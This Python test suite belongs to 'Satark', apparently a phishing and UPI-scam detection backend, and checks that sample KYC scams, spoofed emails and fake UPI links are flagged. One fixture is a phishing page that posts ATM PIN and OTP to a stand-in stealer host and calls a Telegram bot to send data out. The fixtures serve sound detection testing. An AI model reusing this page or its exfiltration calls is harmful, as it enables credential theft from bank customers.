"""End-to-end tests for Satark backend, ML classifier, and live HTTP server."""

import json
import subprocess
import sys
import time
import unittest
import urllib.request

from backend.app import (
    AnalyzeRequest,
    EmailAnalyzeRequest,
    GuardScanRequest,
    SafeMirrorRequest,
    SanityLockEventRequest,
    analyze_email_endpoint,
    analyze_endpoint,
    clear_guard_feed_endpoint,
    clear_sanity_lock_endpoint,
    guard_feed_endpoint,
    guard_scan_endpoint,
    history_endpoint,
    model_info_endpoint,
    presets_endpoint,
    safe_mirror_inspect_endpoint,
    sanity_lock_event_endpoint,
    sanity_lock_feed_endpoint,
    tips_endpoint,
)
from backend.database import clear_guard_feed, clear_reports, clear_sanity_lock_feed
from backend.train_model import train_and_save_models


class SatarkUnitAndApiTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        train_and_save_models()
        clear_reports()

    @classmethod
    def tearDownClass(cls) -> None:
        clear_reports()
        clear_guard_feed()
        clear_sanity_lock_feed()

    def test_dangerous_kyc_scam(self) -> None:
        data = analyze_endpoint(
            AnalyzeRequest(
                text="URGENT: Your SBI YONO account will be blocked in 24 hours. Update KYC at http://sbi-kyc-update.xyz/verify",
                source="test",
            )
        )
        self.assertEqual(data["risk_level"], "Dangerous")
        self.assertGreaterEqual(data["risk_score"], 65)
        self.assertTrue(any(r.get("hi") for r in data["reasons"]))

    def test_suspicious_shortener_and_ip_link(self) -> None:
        res_ip = analyze_endpoint(AnalyzeRequest(text="http://192.168.1.45/login", source="test"))
        self.assertIn(res_ip["risk_level"], {"Suspicious", "Dangerous"})

        res_short = analyze_endpoint(AnalyzeRequest(text="https://bit.ly/claim-reward-now", source="test"))
        self.assertIn(res_short["risk_level"], {"Suspicious", "Dangerous"})

        res_unverified = analyze_endpoint(
            AnalyzeRequest(text="https://chrisleverseo.com/tools/random-url-generator/", source="test")
        )
        self.assertEqual(res_unverified["risk_level"], "Safe")
        self.assertTrue(any(r["code"] == "unverified_domain" for r in res_unverified["reasons"]))

        # Real-world path '@', UUID, and query-param websites must NEVER falsely trigger warnings
        for real_url in (
            "https://medium.com/@someone/how-to-build-an-api-123456",
            "https://claude.ai/chat/12345678-1234-1234-1234-123456789012",
            "https://x.com/elonmusk/status/1234567890123456789",
            "https://www.amazon.in/dp/B09G9BL5CP?ref=ppx_yo2ov_dt_b_fed_asin_title&th=1",
        ):
            r = analyze_endpoint(AnalyzeRequest(text=real_url, source="test"))
            self.assertEqual(r["risk_level"], "Safe", f"False positive on {real_url}: {r}")

    def test_safe_official_link(self) -> None:
        data = analyze_endpoint(AnalyzeRequest(text="https://www.amazon.in/gp/css/order-history", source="test"))
        self.assertEqual(data["risk_level"], "Safe")
        self.assertLess(data["risk_score"], 30)

        for official_url in (
            "https://yonoretail.sbi.bank.in/",
            "https://hdfc.bank.in/",
            "https://cybercrime.gov.in/",
            "https://apply.startup.com/",
        ):
            r = analyze_endpoint(AnalyzeRequest(text=official_url, source="test"))
            self.assertEqual(r["risk_level"], "Safe", f"False positive on {official_url}: {r}")
            self.assertLess(r["risk_score"], 20)

    def test_brand_link_mismatch_and_unicode_homoglyph(self) -> None:
        mismatch = analyze_endpoint(
            AnalyzeRequest(
                text="Dear SBI customer, please verify your profile at https://verify-portal-now.com",
                source="test",
            )
        )
        self.assertIn(mismatch["risk_level"], {"Suspicious", "Dangerous"})
        self.assertTrue(any(r["code"] == "brand_link_mismatch" for r in mismatch["reasons"]))

        homoglyph = analyze_endpoint(
            AnalyzeRequest(text="https://аmazon.in/login", source="test")  # Cyrillic 'а'
        )
        self.assertIn(homoglyph["risk_level"], {"Suspicious", "Dangerous"})
        self.assertTrue(any(r["code"] == "unicode_homoglyph" for r in homoglyph["reasons"]))

    def test_email_fraud_detection(self) -> None:
        res = analyze_email_endpoint(
            EmailAnalyzeRequest(
                sender="SBI Support <sbi-alert99@gmail.com>",
                reply_to="verify@evil-phish.xyz",
                subject="URGENT: Account Suspended",
                body="Update KYC immediately or open kyc_update.apk at http://sbi-kyc-update.xyz",
            )
        )
        self.assertEqual(res["risk_level"], "Dangerous")
        self.assertGreaterEqual(res["risk_score"], 65)
        codes = {r["code"] for r in res["reasons"]}
        self.assertIn("email_display_spoof", codes)
        self.assertIn("email_reply_mismatch", codes)

    def test_image_ocr_scam_detection(self) -> None:
        import io
        from PIL import Image, ImageDraw, ImageFont
        from backend.media_scanner import extract_text_from_image_bytes

        img = Image.new("RGB", (900, 240), color=(255, 255, 255))
        draw = ImageDraw.Draw(img)
        font = ImageFont.truetype("C:/Windows/Fonts/arial.ttf", 34)
        draw.text((30, 50), "URGENT SBI KYC BLOCKED", fill=(0, 0, 0), font=font)
        draw.text((30, 120), "http://sbi-kyc-update.xyz", fill=(0, 0, 0), font=font)
        buf = io.BytesIO()
        img.save(buf, format="PNG")

        extracted = extract_text_from_image_bytes(buf.getvalue(), suffix=".png")
        self.assertTrue(len(extracted) > 5, f"OCR returned empty text: {extracted!r}")
        verdict = analyze_endpoint(AnalyzeRequest(text=extracted, source="image-ocr"))
        self.assertIn(verdict["risk_level"], {"Suspicious", "Dangerous"})

    def test_history_presets_tips_and_model_info(self) -> None:
        hist = history_endpoint(limit=25, risk_level=None)
        self.assertGreaterEqual(hist["stats"]["total"], 1)

        info = model_info_endpoint()
        self.assertIn("text_classifier", info)
        self.assertIn("url_classifier", info)
        self.assertGreaterEqual(len(presets_endpoint()), 5)
        self.assertGreaterEqual(len(tips_endpoint()), 4)

    def test_upi_guard_and_zero_false_positives_on_normal_messages(self) -> None:
        clear_guard_feed_endpoint()

        # 1. Fake UPI cashback collect link -> MUST get red_dot and decoded payee info
        upi_trap = guard_scan_endpoint(
            GuardScanRequest(
                channel="google_messages",
                sender="VM-REWARD",
                text="Congrats! Claim Rs 5000 PhonePe cashback via upi://pay?pa=reward.claim@okaxis&pn=PhonePe%20Cashback&am=5000&tn=Cashback",
                save=True,
            )
        )
        self.assertEqual(upi_trap["guard_badge"], "red_dot")
        self.assertEqual(upi_trap["risk_level"], "Dangerous")
        self.assertEqual(upi_trap["upi_details"]["upi_links"][0]["pa"], "reward.claim@okaxis")
        self.assertTrue(any(r["code"] == "upi_cashback_trap" for r in upi_trap["reasons"]))

        # 2. Normal casual SMS -> MUST get green_tick with score 0
        normal_chat = guard_scan_endpoint(
            GuardScanRequest(
                channel="google_messages",
                sender="Rohan",
                text="Bro class is in lab 3 at 10:30 AM today, bring your charger.",
                save=True,
            )
        )
        self.assertEqual(normal_chat["guard_badge"], "green_tick")
        self.assertEqual(normal_chat["risk_score"], 0)
        self.assertFalse(normal_chat["is_financial_or_scam_related"])

        # 3. Legitimate informational bank debit alert (no link, no UPI pay URI, no lure) -> green_tick
        legit_debit = guard_scan_endpoint(
            GuardScanRequest(
                channel="google_messages",
                sender="HDFCBK",
                text="Rs 250.00 debited from A/c XX4321 on 28-Nov-26 via UPI Ref 6312098123.",
                save=True,
            )
        )
        self.assertEqual(legit_debit["guard_badge"], "green_tick")

        # 4. Spoofed Gmail phishing preview -> red_dot
        gmail_phish = guard_scan_endpoint(
            GuardScanRequest(
                channel="gmail",
                sender="SBI Support <sbi-kyc-alert@gmail.com>",
                subject="URGENT: KYC Suspended",
                text="Update PAN at http://sbi-kyc-update.xyz or open kyc_form.apk",
                save=True,
            )
        )
        self.assertEqual(gmail_phish["guard_badge"], "red_dot")
        self.assertEqual(gmail_phish["risk_level"], "Dangerous")

        feed = guard_feed_endpoint(limit=50, channel=None, badge=None)
        self.assertEqual(feed["stats"]["red_dot"], 2)
        self.assertEqual(feed["stats"]["green_tick"], 2)

        # 5. Integrated hidden phishing/UPI link inside vague message -> red_dot
        embedded = guard_scan_endpoint(
            GuardScanRequest(
                channel="google_messages",
                sender="OfferDesk",
                text="Tap here to claim your reward now",
                embedded_links=["https://hdfc-limit-upgrade.web.app/apply"],
                save=False,
            )
        )
        self.assertEqual(embedded["guard_badge"], "red_dot")
        self.assertTrue(any(r["code"] == "free_hosting_scam_lure" for r in embedded["reasons"]))

        # 6. UPI AutoPay mandate trap -> red_dot
        mandate = guard_scan_endpoint(
            GuardScanRequest(
                channel="google_messages",
                sender="AD-UPIDSK",
                text="Approve cancellation at upi://mandate?pa=cancel.autopay@ybl&am=9999&tn=Cancel",
                save=False,
            )
        )
        self.assertEqual(mandate["guard_badge"], "red_dot")
        self.assertTrue(any(r["code"] == "upi_mandate_trap" for r in mandate["reasons"]))

    def test_zero_risk_safe_mirror_xray(self) -> None:
        phish_html = """
        <html><head><title>State Bank of India - OnlineSBI KYC</title></head>
        <body>
          <h1>Verify ATM PIN & OTP</h1>
          <form action="https://evil-stealer.xyz/steal.php" method="POST">
            <input type="password" name="atm_pin" placeholder="ATM PIN"/>
            <input type="text" name="otp" placeholder="OTP"/>
          </form>
          <img src="https://evil.xyz/p.gif" width="1" height="1"/>
          <a href="https://drop.top/SBI_KYC.apk">Download APK</a>
          <script>fetch("https://api.telegram.org/bot12345:AAFake/sendMessage");</script>
        </body></html>
        """
        res = safe_mirror_inspect_endpoint(
            SafeMirrorRequest(url="http://sbi-yono-kyc.xyz/login", html_override=phish_html)
        )
        self.assertEqual(res["risk_level"], "Dangerous")
        self.assertGreaterEqual(res["risk_score"], 65)
        self.assertGreaterEqual(res["sandbox_stats"]["scripts_neutralized"], 1)
        self.assertGreaterEqual(res["sandbox_stats"]["forms_locked"], 1)
        self.assertGreaterEqual(res["sandbox_stats"]["trackers_blocked"], 1)
        codes = {r["code"] for r in res["reasons"]}
        self.assertIn("mirror_telegram_stealer", codes)
        self.assertIn("mirror_credential_form", codes)
        self.assertIn("mirror_brand_clone", codes)

        # Clean static HTML on official domain -> Safe
        clean_res = safe_mirror_inspect_endpoint(
            SafeMirrorRequest(
                url="https://docs.python.org/3/",
                html_override="<html><head><title>Python 3 Docs</title></head><body><h1>Documentation</h1><p>Welcome</p></body></html>",
            )
        )
        self.assertEqual(clean_res["risk_level"], "Safe")
        self.assertLess(clean_res["risk_score"], 30)

    def test_sanity_lock_escrow_telemetry(self) -> None:
        clear_sanity_lock_endpoint()
        res = sanity_lock_event_endpoint(
            SanityLockEventRequest(
                untrusted_host="sbi-yono-kyc-update.xyz",
                page_url="http://sbi-yono-kyc-update.xyz/login",
                claimed_brand="SBI / OnlineSBI",
                official_domain="sbi.co.in",
                field_type="ATM PIN / 6-Digit OTP",
                action_taken="locked_submit",
                source="extension",
            )
        )
        self.assertEqual(res["status"], "locked")
        self.assertIn("sbi.co.in", res["warning_en"])
        self.assertIn("sbi-yono-kyc-update.xyz", res["warning_hi"])
        feed = sanity_lock_feed_endpoint(limit=20)
        self.assertEqual(feed["stats"]["total_locks"], 1)
        self.assertEqual(feed["stats"]["credentials_saved"], 1)

    def test_aws_lambda_mangum_event(self) -> None:
        from aws.lambda_handler import handler

        event = {
            "version": "2.0",
            "routeKey": "POST /api/analyze",
            "rawPath": "/api/analyze",
            "rawQueryString": "",
            "headers": {"content-type": "application/json"},
            "requestContext": {
                "accountId": "123456789012",
                "apiId": "satarkapi",
                "http": {"method": "POST", "path": "/api/analyze", "protocol": "HTTP/1.1", "sourceIp": "127.0.0.1"},
                "requestId": "test-req-1",
                "stage": "$default",
            },
            "body": json.dumps({"text": "URGENT: SBI KYC blocked http://sbi-kyc-update.xyz", "source": "aws-test"}),
            "isBase64Encoded": False,
        }
        resp = handler(event, {})
        self.assertEqual(resp["statusCode"], 200)
        payload = json.loads(resp["body"])
        self.assertEqual(payload["risk_level"], "Dangerous")
        self.assertGreaterEqual(payload["risk_score"], 65)

    def test_live_http_server_roundtrip(self) -> None:
        proc = subprocess.Popen(
            [sys.executable, "-m", "uvicorn", "backend.app:app", "--host", "127.0.0.1", "--port", "8765"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        try:
            ready = False
            for _ in range(25):
                try:
                    with urllib.request.urlopen("http://127.0.0.1:8765/api/health", timeout=1) as resp:
                        if resp.status == 200:
                            ready = True
                            break
                except Exception:
                    time.sleep(0.25)
            self.assertTrue(ready, "Uvicorn test server failed to start")

            with urllib.request.urlopen("http://127.0.0.1:8765/", timeout=2) as home_resp:
                html = home_resp.read().decode("utf-8")
                self.assertEqual(home_resp.status, 200)
                self.assertIn("Satark", html)

            with urllib.request.urlopen("http://127.0.0.1:8765/guard", timeout=2) as guard_resp:
                guard_html = guard_resp.read().decode("utf-8")
                self.assertEqual(guard_resp.status, 200)
                self.assertIn("Satark Guard", guard_html)

            with urllib.request.urlopen("http://127.0.0.1:8765/mirror", timeout=2) as mirror_resp:
                mirror_html = mirror_resp.read().decode("utf-8")
                self.assertEqual(mirror_resp.status, 200)
                self.assertIn("Satark Safe Mirror", mirror_html)

            with urllib.request.urlopen("http://127.0.0.1:8765/sanity-lock", timeout=2) as sl_resp:
                sl_html = sl_resp.read().decode("utf-8")
                self.assertEqual(sl_resp.status, 200)
                self.assertIn("20-Second Sanity Lock", sl_html)

            req = urllib.request.Request(
                "http://127.0.0.1:8765/api/analyze",
                data=json.dumps({"text": "India Post: pay Rs 25 redelivery fee at http://indiapost-track.click"}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=2) as api_resp:
                body = json.loads(api_resp.read().decode("utf-8"))
                self.assertEqual(body["risk_level"], "Dangerous")
                self.assertGreaterEqual(body["risk_score"], 65)
        finally:
            proc.terminate()
            proc.wait(timeout=5)
            if proc.stdout:
                proc.stdout.close()
            if proc.stderr:
                proc.stderr.close()


if __name__ == "__main__":
    unittest.main()
